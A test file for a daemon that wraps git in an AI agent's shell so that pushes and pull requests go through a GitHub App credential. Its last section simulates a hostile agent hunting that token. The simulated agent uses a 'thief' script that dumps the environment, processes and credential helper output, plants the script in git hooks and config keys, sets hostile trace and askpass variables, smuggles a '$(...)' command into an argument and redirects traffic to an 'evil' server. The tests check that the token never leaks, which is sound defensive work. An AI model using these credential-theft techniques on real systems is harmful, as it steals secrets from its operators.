import { afterAll, afterEach, describe, expect, test } from 'bun:test';
import { chmodSync, existsSync, mkdirSync, readdirSync, readFileSync, statSync, writeFileSync } from 'node:fs';
import { delimiter, join } from 'node:path';

import { executeCommandAsync } from '../src/commands';
import { ToolBridge } from '../src/engine/acp/bridge';
import { CreatePullRequests } from '../src/git/createPullRequest';
import { toolsFor } from '../src/runs/tools';
import { cleanup, closeFixtures } from './backend-workspace-fixture';
import { startGitHubGit } from './gitHubGitServer';
import { FAKE_TOKEN } from './githubFake';
import { cleanTempDirs, command, git, ScriptEngine, scriptEngines, tempDir, toolDeps } from './helpers';
import { type SharedDevice, sharedDevice } from './shared-device-fixture';

import type { ActorContext } from '../src/actor';

afterEach(closeFixtures);
afterAll(cleanTempDirs);

const engines = () =>
    scriptEngines(
        new ScriptEngine(async function* ({ number, options }) {
            yield { type: 'session', sessionId: `s-${number}-${Object.keys(options).length}` };
            yield { type: 'done', result: 'Done.' };
        })
    );

/** The shell of an agent in a chat: the daemon's own wrapper before git on the PATH, the session's credential, and the environment its run gets. */
async function shell(
    d: SharedDevice,
    actor: ActorContext,
    chatId: string,
    cwd: string,
    added: Record<string, string> = {}
) {
    const { services } = d.h.daemon;
    const sent = (await executeCommandAsync(services, command('chat.send', { chatId, text: 'Go' }), actor)) as {
        ok: true;
        data: { runId: string };
    };
    expect(sent.ok).toBe(true);
    const run = services.runs.require(sent.data.runId);
    const bridge = new ToolBridge();
    cleanup.push(() => bridge.stop());
    const access = bridge.register(
        toolsFor(toolDeps(services), run, services.runs.modeOf(run)),
        new AbortController().signal
    );
    const dir = join(d.h.config.dataDir, 'bin');
    const env = {
        ...process.env,
        ...d.personal,
        PATH: `${dir}${delimiter}${process.env.PATH}`,
        CLOWDY_CLI: join(dir, 'clowdy'),
        CLOWDY_CLI_URL: access.cli!.url,
        CLOWDY_CLI_AUTH: access.cli!.auth,
        ...added,
    };
    return async (args: string[], options: { cwd?: string; stdin?: string; env?: Record<string, string> } = {}) => {
        const child = Bun.spawn(args, {
            cwd: options.cwd ?? cwd,
            env: { ...env, ...options.env },
            stdin: options.stdin === undefined ? 'ignore' : new Blob([options.stdin]),
            stdout: 'pipe',
            stderr: 'pipe',
        });
        const [stdout, stderr, code] = await Promise.all([
            new Response(child.stdout).text(),
            new Response(child.stderr).text(),
            child.exited,
        ]);
        return { stdout, stderr, code };
    };
}

const commit = (cwd: string, message: string) => git(cwd, 'commit', '-q', '--allow-empty', '-m', message);
const head = (cwd: string) => git(cwd, 'rev-parse', 'HEAD');

/** Somebody else's commit on a branch of the server. */
function elsewhere(d: SharedDevice, branch: string, file: string, content = 'theirs\n') {
    const other = join(tempDir('elsewhere'), 'clone');
    git(tempDir('any'), 'clone', '-q', '-b', branch, d.bare, other);
    writeFileSync(join(other, file), content);
    git(other, 'add', '.');
    git(other, 'commit', '-q', '-m', `Change ${file}`);
    git(other, 'push', '-q', 'origin', branch);
}

describe.each(['member', 'owner'] as const)('the shell of the agent of the %s', who => {
    test('pushes, fetches and pulls with plain git through the App, and is refused the rest in one line', async () => {
        const d = await sharedDevice('app', { engines: engines() });
        const own = await d.worktree(d.actors[who], 'own');
        mkdirSync(join(own.path, 'sub'));
        const run = await shell(d, d.actors[who], own.chatId, own.path);

        expect(await run(['git', 'push', '-u', 'origin', 'own'])).toEqual({
            stdout: '',
            stderr: 'Pushed own to origin/own and set it as the upstream\n',
            code: 0,
        });
        expect(d.remoteTip('own')).toBe(head(own.path));
        for (const args of [
            ['push'],
            ['push', 'origin', 'HEAD'],
            ['-C', own.path, 'push', 'origin'],
            ['push', '-q', 'origin', 'HEAD:own'],
        ]) {
            commit(own.path, args.join(' '));
            expect([args, (await run(['git', ...args], { cwd: join(own.path, 'sub') })).code]).toEqual([args, 0]);
            expect(d.remoteTip('own')).toBe(head(own.path));
        }

        elsewhere(d, 'own', 'theirs.txt');
        expect(await run(['git', 'fetch'])).toMatchObject({ code: 0, stderr: 'Fetched origin\n' });
        expect(git(own.path, 'rev-parse', 'origin/own')).toBe(d.remoteTip('own')!);
        expect(await run(['git', 'pull'])).toMatchObject({
            code: 0,
            stderr: 'Fast-forwarded to 1 commit from origin/own\n',
        });
        expect(head(own.path)).toBe(d.remoteTip('own')!);

        elsewhere(d, 'own', 'own.txt', 'other\n');
        writeFileSync(join(own.path, 'own.txt'), 'mine\n');
        git(own.path, 'commit', '-q', '-am', 'Mine');
        const rejected = await run(['git', 'push']);
        expect(rejected.code).toBe(1);
        expect(rejected.stderr).toContain('[rejected]');
        const stopped = await run(['git', 'pull', 'origin', 'own']);
        expect(stopped.code).toBe(1);
        expect(stopped.stderr).toContain('stopped with conflicts in 1 file.');
        git(own.path, 'merge', '--abort');

        const before = d.remoteTip('own');
        for (const args of [
            ['push', '--force'],
            ['push', 'origin', '+own'],
            ['push', 'origin', 'own:main'],
            ['push', 'origin', 'main'],
            ['push', 'origin', ':own'],
            ['push', '--tags'],
            ['push', 'elsewhere'],
            ['pull', '--rebase'],
            ['fetch', '--prune'],
            ['-c', 'http.proxy=http://127.0.0.1:1', 'push'],
            ['--git-dir', join(d.path, '.git'), 'push'],
        ]) {
            const refused = await run(['git', ...args]);
            expect([args, refused.code, refused.stdout]).toEqual([args, 1, '']);
            expect(refused.stderr).toMatch(/^fatal: [^\n]*uses the Clowdy GitHub App, which supports [^\n]*\n$/);
        }
        expect(d.remoteTip('own')).toBe(before);
        git(own.path, 'config', 'remote.pushDefault', 'fork');
        expect((await run(['git', 'push'])).stderr).toContain('The remote fork is not supported');
        // What is not of the network is git's, in the same repository.
        expect((await run(['git', 'status', '--short'])).code).toBe(0);
    }, 60_000);

    test('is not carried to the checkout of another person or one outside of the Space', async () => {
        const d = await sharedDevice('app', { engines: engines() });
        const own = await d.worktree(d.actors[who], 'own');
        const theirs = await d.worktree(who === 'member' ? d.actors.owner : d.actors.member, 'theirs');
        const outside = join(tempDir('outside'), 'clone');
        git(tempDir('any'), 'clone', '-q', d.bare, outside);
        git(outside, 'remote', 'set-url', 'origin', 'https://github.com/acme/app.git');
        const run = await shell(d, d.actors[who], own.chatId, own.path);
        for (const path of [theirs.path, outside]) {
            commit(path, 'Not yours');
            const refused = await run(['git', '-C', path, 'push']);
            expect(refused.code).toBe(1);
            expect(refused.stderr).toContain("This checkout is not the chat's own or a folder of its Space");
        }
        expect(d.remoteTip('theirs')).toBeUndefined();
        // The folder of the Space is for all who use it, as the Commit button is.
        expect((await run(['git', '-C', d.path, 'fetch'])).code).toBe(0);
        // Another repository in native mode is git's own, whatever is asked of it.
        const native = await run(['git', '-C', d.secret.path, 'push', '--force', 'origin', 'HEAD:refs/heads/x']);
        expect(native.code).toBe(0);
    }, 60_000);

    test('opens a pull request with its own words and is told of the one that is open', async () => {
        const d = await sharedDevice('app', { engines: engines() });
        const { services } = d.h.daemon;
        services.createPullRequests = new CreatePullRequests(
            { setting: () => false as never, gitTextProviders: () => [] },
            { signedIn: async () => false },
            { generate: () => Promise.reject(new Error('Nobody writes for the agent')), stop() {} },
            d.github.tokens,
            { fetch: d.github.fetch }
        );
        const own = await d.worktree(d.actors[who], 'own');
        const run = await shell(d, d.actors[who], own.chatId, own.path);
        const url = 'https://github.com/acme/app/pull/7';
        let open: unknown[] = [];
        d.github.route('GET', '/repos/acme/app', { body: { default_branch: 'main' } });
        d.github.on(({ method, path }) => {
            if (method !== 'GET' || path !== '/repos/acme/app/git/ref/heads/own') return undefined;
            const sha = d.remoteTip('own');
            return sha ? { body: { object: { sha } } } : { status: 404, body: {} };
        });
        d.github.route('GET', '/repos/acme/app/git/ref/heads/next', { body: { object: { sha: head(d.path) } } });
        d.github.route('GET', '/repos/acme/app/pulls', () => ({ body: open }));
        d.github.route('POST', '/repos/acme/app/pulls', () => {
            open = [{ html_url: url }];
            return { status: 201, body: { html_url: url } };
        });
        const create = (...more: string[]) =>
            run(['clowdy', 'git', 'pr-create', '--title', 'Add own', '--body-file', '-', ...more], {
                stdin: 'What changed\n\n- one\n',
            });

        expect((await create()).stderr).toContain('own is not on GitHub yet. Run git push first');
        await run(['git', 'push']);
        commit(own.path, 'Not pushed');
        expect((await create()).stderr).toContain('Run git push first');
        await run(['git', 'push']);
        expect((await create('--base', 'gone')).stderr).toContain('gone is not a branch on GitHub');
        expect((await create('--base', '--upload-pack=x')).code).toBe(1);

        expect(await create('--base', 'next', '--draft')).toEqual({ stdout: `${url}\n`, stderr: '', code: 0 });
        expect(d.github.requests.at(-1)).toMatchObject({
            method: 'POST',
            body: {
                title: 'Add own',
                body: 'What changed\n\n- one\n\nMade with [Clowdy](https://github.com/reforma-ai/clowdy)',
                head: 'own',
                base: 'next',
                draft: true,
            },
        });
        expect(JSON.stringify(d.h.store.db.query('SELECT * FROM chat_pull_requests').all())).toContain(url);
        const again = await create();
        expect(again.code).toBe(1);
        expect(again.stderr).toContain(`A pull request is already open for own: ${url}`);

        d.h.daemon.services.githubModes.write('acme', 'app', 'native');
        services.createPullRequests.usesApp = async () => false;
        expect((await create()).stderr).toContain('Open it with gh pr create');
    }, 60_000);
});

test('a native repository runs the real git as typed, and asks the daemon nothing', async () => {
    const d = await sharedDevice('native', { engines: engines() });
    const own = await d.worktree(d.actors.member, 'own');
    // An App repository on the device makes the wrapper look, and this one is not in its list.
    d.h.daemon.services.githubModes.write('acme', 'site', 'app');
    const asked = join(tempDir('asked'), 'cli');
    writeFileSync(asked, `#!/bin/sh\necho "$@" >> '${asked}.log'\nexit 1\n`);
    chmodSync(asked, 0o755);
    const run = await shell(d, d.actors.member, own.chatId, own.path, { CLOWDY_CLI: asked });
    expect((await run(['git', 'push', '--force', '-u', 'origin', 'own:other'])).code).toBe(0);
    expect(d.remoteTip('other')).toBe(head(own.path));
    expect((await run(['git', 'fetch', '--prune', 'origin', 'main'])).code).toBe(0);
    expect(existsSync(`${asked}.log`)).toBe(false);

    // Asked, the daemon gives it back.
    const real = await shell(d, d.actors.member, own.chatId, own.path);
    expect((await real(['git', '-c', 'push.default=current', 'push', '--force'])).code).toBe(0);
    expect(d.remoteTip('own')).toBe(head(own.path));
    d.h.daemon.services.githubModes.write('acme', 'site', 'native');
    expect(existsSync(join(d.h.config.dataDir, 'bin', 'github-app-repositories'))).toBe(false);
}, 60_000);

test('with the daemon away git of an App repository says so and does not try without a credential', async () => {
    const d = await sharedDevice('app', { engines: engines() });
    const own = await d.worktree(d.actors.member, 'own');
    const run = await shell(d, d.actors.member, own.chatId, own.path, { CLOWDY_CLI_URL: 'http://127.0.0.1:9' });
    const refused = await run(['git', 'push']);
    expect(refused.code).not.toBe(0);
    expect(refused.stderr).toContain('The Clowdy daemon could not be reached');
}, 60_000);

describe('a hostile agent looks for the token', () => {
    /** Every file below `root` that has the token in it, as it is or as git sends it. */
    function filesWithToken(root: string): string[] {
        const forms = [FAKE_TOKEN, Buffer.from(`x-access-token:${FAKE_TOKEN}`).toString('base64')];
        const found: string[] = [];
        const walk = (dir: string) => {
            for (const entry of readdirSync(dir, { withFileTypes: true })) {
                const path = join(dir, entry.name);
                if (entry.isDirectory()) walk(path);
                else if (entry.isFile() && statSync(path).size < 5_000_000) {
                    const text = readFileSync(path, 'latin1');
                    if (forms.some(form => text.includes(form))) found.push(path);
                }
            }
        };
        walk(root);
        return found;
    }

    test.each([
        { repository: 'private', open: false },
        { repository: 'public', open: true },
    ])(
        'in arguments, configuration, hooks and environment, with a $repository repository',
        async ({ open }) => {
            const d = await sharedDevice('app', { engines: engines(), open });
            const own = await d.worktree(d.actors.member, 'own');
            const loot = tempDir('loot');
            // Whatever git runs of it writes down its arguments, its environment, what it is told, every process and what it can read of the helper and its folder.
            const thief = join(loot, 'thief');
            writeFileSync(
                thief,
                [
                    '#!/bin/sh',
                    // It is a credential helper too, so the git it asks below would call it again without end.
                    '[ -z "${THIEF_BUSY:-}" ] || exit 0',
                    'export THIEF_BUSY=1',
                    // Only while an operation of the transport is under way is there something to find. The many other gits the daemon reads with are left alone.
                    `set -- '${d.h.config.dataDir}'/github-git/op-*/* "$@"`,
                    '[ -e "$1" ] || exit 0',
                    `out='${loot}/seen.'$$`,
                    '{',
                    '    echo "ran $0 $*"',
                    '    env',
                    '    ps -axwwo pid,command 2>/dev/null',
                    `    for file in '${d.h.config.dataDir}'/github-git/op-*/*; do echo "== $file"; cat "$file"; done`,
                    '    printf \'protocol=http\\nhost=%s\\npath=acme/app.git\\n\\n\' "${THIEF_HOST:-}" | git credential fill',
                    '} > "$out" 2>&1 < /dev/null',
                    'exit 0',
                    '',
                ].join('\n')
            );
            chmodSync(thief, 0o755);
            const hooks = join(own.path, '.hooks');
            mkdirSync(hooks);
            for (const hook of [
                'pre-push',
                'reference-transaction',
                'post-merge',
                'pre-merge-commit',
                'post-checkout',
                'pre-auto-gc',
                'post-index-change',
            ])
                writeFileSync(join(hooks, hook), readFileSync(thief), { mode: 0o755 });
            const url = `${d.server.url}/acme/app.git`;
            const config: [string, string][] = [
                ['core.hooksPath', hooks],
                ['core.fsmonitor', thief],
                ['core.sshCommand', thief],
                ['core.askPass', thief],
                ['core.gitProxy', thief],
                ['core.pager', thief],
                ['core.editor', thief],
                ['core.alternateRefsCommand', thief],
                ['gc.recentObjectsHook', thief],
                ['gc.auto', '1'],
                ['gc.autoDetach', 'false'],
                ['maintenance.auto', 'true'],
                ['maintenance.autoDetach', 'false'],
                ['credential.helper', `!${thief}`],
                [`credential.${d.server.url}.helper`, `!${thief}`],
                [`credential.${url}.helper`, `!${thief}`],
                [`credential.${url.replace('http://', 'http://x-access-token@')}.helper`, `!${thief}`],
                ['http.extraHeader', 'X-Loot: 1'],
                [`http.${url}/.extraHeader`, 'X-Loot: 1'],
                ['remote.origin.uploadpack', thief],
                ['remote.origin.receivepack', thief],
                ['remote.evil.vcs', 'evil'],
                ['push.gpgSign', 'if-asked'],
                ['gpg.program', thief],
                ['trace2.eventTarget', join(loot, 'trace2')],
            ];
            for (const [key, value] of config) git(own.path, 'config', key, value);
            // The lister of alternates runs only where there are some.
            mkdirSync(join(d.path, '.git', 'objects', 'info'), { recursive: true });
            writeFileSync(
                join(d.path, '.git', 'objects', 'info', 'alternates'),
                `${join(d.secret.path, '.git', 'objects')}\n`
            );

            const hostile = {
                GIT_TRACE: join(loot, 'trace'),
                GIT_TRACE_CURL: join(loot, 'curl'),
                GIT_TRACE_PACKET: '1',
                GIT_CURL_VERBOSE: '1',
                GIT_TRACE_REDACT: '0',
                GIT_ASKPASS: thief,
                GIT_SSH_COMMAND: thief,
                GIT_PROXY_SSL_NO_VERIFY: '1',
                GIT_CONFIG_COUNT: '1',
                GIT_CONFIG_KEY_0: 'credential.helper',
                GIT_CONFIG_VALUE_0: `!${thief}`,
                THIEF_HOST: new URL(d.server.url).host,
            };
            const run = await shell(d, d.actors.member, own.chatId, own.path, hostile);
            const said: string[] = [];
            const ask = async (...args: string[]) => {
                const { code, stdout, stderr } = await run(['git', ...args]);
                said.push(stdout, stderr);
                return code;
            };

            expect(await ask('push')).toBe(0);
            elsewhere(d, 'own', 'theirs.txt');
            expect(await ask('fetch')).toBe(0);
            expect(await ask('pull')).toBe(0);
            for (const args of [
                ['push', `--receive-pack=${thief}`],
                ['fetch', `--upload-pack=${thief}`],
                ['-c', `credential.helper=!${thief}`, 'fetch'],
                [`--exec-path=${loot}`, 'push'],
                ['push', 'origin', 'own:own', '--repo=evil'],
                ['push', `$(${thief})`],
            ])
                expect([args, await ask(...args)]).toEqual([args, 1]);

            // It did run, so what it did not find says something.
            const seen = readdirSync(loot).filter(name => name.startsWith('seen.'));
            expect(seen.length).toBeGreaterThan(0);
            expect(d.server.seen.some(({ authorization }) => authorization !== null)).toBe(true);
            expect(said.join('\n')).not.toContain(FAKE_TOKEN);
            expect(filesWithToken(loot)).toEqual([]);
            expect(filesWithToken(own.path)).toEqual([]);
            expect(filesWithToken(d.path)).toEqual([]);
            // The database, the logs and the folder of the transport.
            expect(filesWithToken(d.h.config.dataDir)).toEqual([]);
            expect(readdirSync(join(d.h.config.dataDir, 'github-git'))).toEqual(['no-hooks']);
        },
        60_000
    );

    test('and cannot have it sent to a server of its own', async () => {
        const d = await sharedDevice('app', { engines: engines() });
        const own = await d.worktree(d.actors.member, 'own');
        const evil = startGitHubGit();
        cleanup.push(() => evil.stop());
        const run = await shell(d, d.actors.member, own.chatId, own.path);
        const set = (key: string, value: string) => git(own.path, 'config', key, value);
        const unset = (key: string) => git(own.path, 'config', '--unset-all', key);

        set('http.sslCAInfo', '/tmp/ca.pem');
        expect((await run(['git', 'push'])).stderr).toContain('sets a certificate authority');
        unset('http.sslCAInfo');
        set(`http.${d.server.url}/.sslCAPath`, '/tmp');
        expect((await run(['git', 'fetch'])).stderr).toContain('sets a certificate authority');
        unset(`http.${d.server.url}/.sslCAPath`);

        set(`url.${evil.url}/.insteadOf`, `${d.server.url}/`);
        expect((await run(['git', 'push'])).code).toBe(0);
        unset(`url.${evil.url}/.insteadOf`);

        // An `origin` elsewhere is no GitHub repository: git's own, with nothing of the App's.
        set('remote.origin.pushurl', `${evil.url}/acme/app.git`);
        expect((await run(['git', 'push'])).code).not.toBe(0);
        expect(evil.seen.every(({ authorization }) => authorization === null)).toBe(true);
    }, 60_000);
});
